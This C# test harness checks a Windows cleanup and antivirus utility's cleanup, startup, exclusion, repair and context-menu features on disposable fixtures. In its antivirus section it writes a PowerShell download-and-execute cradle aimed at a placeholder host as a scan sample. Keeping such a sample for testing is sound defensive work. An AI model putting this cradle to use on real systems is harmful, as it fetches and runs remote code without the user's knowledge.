using Microsoft.Win32;
using SentinelCore.Desktop;

namespace SentinelCore.ReadTests;

// DESK-55 homologation of real actions on disposable fixtures only.
// Gated entry point (--desk55-homolog): never runs in the automated
// validation suite. It creates its own temp roots and unique HKCU
// fixture values, exercises the production code paths, restores or
// removes everything it created, and prints one PASS/FAIL line per
// check. It never targets pre-existing personal files, never runs
// elevated repairs (SFC/DISM/network/Store/time) and never runs the
// system-cleanup helper against the real Windows folders.
internal static class Desk55Homologation
{
    private static int passed;
    private static int failed;

    private static void Check(bool ok, string label)
    {
        if (ok) { passed++; Console.WriteLine("PASS: " + label); }
        else { failed++; Console.WriteLine("FAIL: " + label); }
    }

    internal static int Run()
    {
        var now = DateTimeOffset.UtcNow;
        Console.WriteLine("DESK-55 homologation fixtures descartaveis " + now.ToString("o"));
        Check(!DeepCleanup.IsAdministrator(),
            "sessao nao elevada (RL LIMITED esperado)");
        var baseDir = Path.Combine(Path.GetTempPath(),
            "sc-desk55-" + Guid.NewGuid().ToString("N"));
        var local = Path.Combine(baseDir, "Local");
        var roaming = Path.Combine(baseDir, "Roaming");
        var home = Path.Combine(baseDir, "Home");
        var windows = Path.Combine(baseDir, "Windows");
        var programData = Path.Combine(baseDir, "ProgramData");
        var quarantine = Path.Combine(baseDir, "QuarentenaLimpeza");
        var roots = new Dictionary<string, string>
        {
            ["local"] = local, ["roaming"] = roaming, ["home"] = home,
            ["windows"] = windows, ["programdata"] = programData
        };
        string Make(string root, string relative, int bytes, int ageDays)
        {
            var path = Path.Combine(root, relative);
            Directory.CreateDirectory(Path.GetDirectoryName(path)!);
            File.WriteAllBytes(path, new byte[bytes]);
            var when = now.UtcDateTime.AddDays(-ageDays);
            File.SetCreationTimeUtc(path, when);
            File.SetLastWriteTimeUtc(path, when);
            return path;
        }
        var startupName = "SentinelCoreDesk55Fixture" +
            Guid.NewGuid().ToString("N")[..8];
        var menuWasInstalled = AntivirusExtras.ContextMenuInstalled();
        try
        {
            // 1) Deep cleanup (user level) on fixture roots: scan,
            // estimate, move to reversible quarantine, undo.
            var chrome = Make(local, Path.Combine("Google", "Chrome",
                "User Data", "Default", "Cache", "Cache_Data", "a.bin"), 128, 3);
            var chromeExe = Make(local, Path.Combine("Google", "Chrome",
                "User Data", "Default", "Cache", "Cache_Data", "evil.exe"), 128, 30);
            var npm = Make(local, Path.Combine("npm-cache", "_cacache", "b"), 256, 10);
            var recent = Make(local, Path.Combine("npm-cache", "recent"), 256, 1);
            var scan = DeepCleanup.Scan(roots, now, CancellationToken.None, _ => false);
            Check(scan.Accepted && scan.Candidates.Length == 2,
                "limpeza profunda usuario: estimativa fixture 2 candidatos");
            var moved = DeepCleanup.Execute(roots, quarantine,
                scan.Candidates, now, CancellationToken.None);
            Check(moved.Accepted && moved.Moved == 2 &&
                  !File.Exists(chrome) && !File.Exists(npm) &&
                  File.Exists(chromeExe) && File.Exists(recent),
                "limpeza profunda usuario: moveu so elegiveis p/ quarentena");
            Check(moved.SessionId is not null && File.Exists(Path.Combine(
                    quarantine, moved.SessionId, "manifesto.json")),
                "limpeza profunda usuario: manifesto da sessao presente");
            var undo = DeepCleanup.Undo(roots, quarantine,
                moved.SessionId!, CancellationToken.None);
            Check(undo.Accepted && undo.Restored == 2 &&
                  File.Exists(chrome) && File.Exists(npm),
                "limpeza profunda usuario: desfazer restaurou fixture");

            // 2) System level: fixture scan only. The elevated helper
            // targets production roots, so it is NOT executed here.
            Make(windows, Path.Combine("Temp", "velho.tmp"), 64, 10);
            Make(windows, Path.Combine("SoftwareDistribution", "Download",
                "pacote.cab"), 64, 10);
            Make(windows, Path.Combine("Logs", "CBS", "cbs.log"), 64, 40);
            Make(windows, Path.Combine("Temp", "novo.tmp"), 64, 1);
            var system = DeepCleanup.ScanSystem(roots, now, CancellationToken.None);
            Check(system.Any(e => e.CategoryId == "temp-windows" && e.Files == 1) &&
                  system.Any(e => e.CategoryId == "windows-update" && e.Files == 1) &&
                  system.Any(e => e.CategoryId == "logs-cbs" && e.Files == 1),
                "limpeza sistema fixture: scan estima categorias fechadas");
            Check(system.Any(e => e.CategoryId == "recycle" &&
                      e.State is "somente-relatorio" or "parcial" or "indisponivel") &&
                  DeepCleanup.SystemCategoryById("recycle") is null &&
                  DeepCleanup.SystemCategoryById("windows-old") is null,
                "limpeza sistema: lixeira/Windows.old somente relatorio");
            Console.WriteLine("NAO EXECUTADO: helper elevado de limpeza " +
                "do sistema contra pastas reais do Windows (UAC/producao).");

            // 3) Startup HKCU fixture: unique Run value created here,
            // disabled via production session, undone, value removed.
            using (var run = Registry.CurrentUser.CreateSubKey(
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true))
                run!.SetValue(startupName, "cmd.exe /c exit 0");
            var plan = StartupPlanBuilder.Build(new StartupSnapshot(1, now,
                [new("user", "consultada")],
                [new(startupName, "user", "habilitado")]));
            using (var session = StartupSession.TryOpenProduction(plan, [startupName]))
            {
                Check(session is not null,
                    "startup HKCU fixture: sessao producao aberta");
                var applied = session!.Apply(session.Confirm(),
                    CancellationToken.None);
                var store = new StartupRegistryStore();
                var present = store.TryReadApproval(startupName, out var bytes);
                Check(applied.Accepted && applied.Applied == 1 && present &&
                      ReadStartup.ApprovalState(bytes) == "desabilitado",
                    "startup HKCU fixture: desativacao reversivel aplicada");
                var undone = session.Undo();
                var presentAfter = store.TryReadApproval(startupName, out _);
                Check(undone.Accepted && !presentAfter,
                    "startup HKCU fixture: desfazer removeu aprovacao criada");
            }

            // 4) Antivirus exclusions on a fixture record file, plus a
            // fixture scan/quarantine/undo of a harmless script file.
            var suspect = Path.Combine(baseDir, "fixture-suspeito.ps1");
            File.WriteAllText(suspect,
                "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://exemplo.invalid/x')");
            var scanAv = AntivirusScan.Scan(suspect, CancellationToken.None);
            Check(scanAv.Accepted && scanAv.Sha256.Length == 64,
                "antivirus fixture: varredura local com SHA-256");
            var exclusionsPath = Path.Combine(baseDir, "exclusoes.json");
            Check(AntivirusExtras.SaveExclusions(exclusionsPath,
                    [new AntivirusExclusion("hash", scanAv.Sha256,
                        "fixture DESK-55", now, now.AddDays(30)),
                     new AntivirusExclusion("caminho", suspect,
                        "fixture DESK-55", now, now.AddDays(30))]) &&
                  AntivirusExtras.ActiveExclusion(
                      AntivirusExtras.LoadExclusions(exclusionsPath),
                      suspect, scanAv.Sha256, now) is not null,
                "antivirus exclusoes fixture: hash/caminho ativos registrados");
            Check(AntivirusExtras.ActiveExclusion(
                    [new AntivirusExclusion("hash", scanAv.Sha256, "fixture",
                        now.AddDays(-40), now.AddDays(-1))],
                    suspect, scanAv.Sha256, now) is null,
                "antivirus exclusoes fixture: expirada nao aplica");
            Check(AntivirusExtras.SaveExclusions(exclusionsPath, []) &&
                  AntivirusExtras.LoadExclusions(exclusionsPath).Length == 0,
                "antivirus exclusoes fixture: remocao do registro fixture");
            Console.WriteLine("NAO EXECUTADO: AddExclusion/RemoveExclusion " +
                "de producao (alteraria config real do usuario).");

            // 5) Guided repairs: catalog/dry checks only here. The
            // first DESK-55 run proved ipconfig /flushdns requires
            // elevation on this Windows (exit 1, "requer elevacao"),
            // so dns-flush/time-sync are declared elevated (UAC) and
            // are not executed from this non-elevated homologation.
            Check(GuidedRepairs.Catalog.Length >= 9 &&
                  GuidedRepairs.ById("dns-flush") is { Elevated: true } &&
                  GuidedRepairs.ById("time-sync") is { Elevated: true } &&
                  GuidedRepairs.ById("sfc") is { Elevated: true } &&
                  GuidedRepairs.ById("dism-restore") is { Elevated: true } &&
                  GuidedRepairs.ById("network-reset") is { Elevated: true } &&
                  GuidedRepairs.ById("comando-arbitrario") is null,
                "reparos guiados: catalogo fechado, elevados declarados");
            Check(GuidedRepairs.RunElevatedHelper(
                    [GuidedRepairs.HelperFlag, "sfc"]) == 1,
                "reparos guiados: helper elevado recusa sessao nao elevada");
            Console.WriteLine("NAO EXECUTADO: DNS/horario/SFC/DISM/rede/Store/" +
                "Windows Update/impressao (risco ou efeito real).");

            // 6) Explorer context menu HKCU: install, verify, remove.
            // Skipped as a toggle if it was already installed, so a
            // pre-existing user choice is never overwritten.
            if (menuWasInstalled)
            {
                Console.WriteLine("NAO EXECUTADO: menu Explorador ja " +
                    "estava instalado; estado preexistente preservado.");
                Check(AntivirusExtras.ContextMenuInstalled(),
                    "menu Explorador HKCU: preexistente confirmado");
            }
            else
            {
                Check(AntivirusExtras.SetContextMenu(true) &&
                      AntivirusExtras.ContextMenuInstalled(),
                    "menu Explorador HKCU: instalado");
                using var command = Registry.CurrentUser.OpenSubKey(
                    @"Software\Classes\*\shell\SentinelCoreScan\command", false);
                var value = command?.GetValue("") as string ?? "";
                Check(value.Contains("--analisar") && value.Contains("\"%1\""),
                    "menu Explorador HKCU: comando cita caminho selecionado");
                Check(AntivirusExtras.SetContextMenu(false) &&
                      !AntivirusExtras.ContextMenuInstalled(),
                    "menu Explorador HKCU: removido (reversivel)");
            }
        }
        catch (Exception ex)
        {
            failed++;
            Console.WriteLine("FAIL: excecao " + ex.GetType().Name + ": " + ex.Message);
        }
        finally
        {
            try
            {
                using var run = Registry.CurrentUser.OpenSubKey(
                    @"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true);
                run?.DeleteValue(startupName, false);
                using var approval = Registry.CurrentUser.OpenSubKey(
                    @"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\Run", true);
                approval?.DeleteValue(startupName, false);
            }
            catch { }
            if (!menuWasInstalled)
            {
                try { AntivirusExtras.SetContextMenu(false); } catch { }
            }
            try { Directory.Delete(baseDir, true); } catch { }
            Console.WriteLine("fixture removida: " + !Directory.Exists(baseDir));
        }
        Console.WriteLine($"DESK-55 homologation: {passed} passed, {failed} failed.");
        return failed == 0 ? 0 : 1;
    }
}
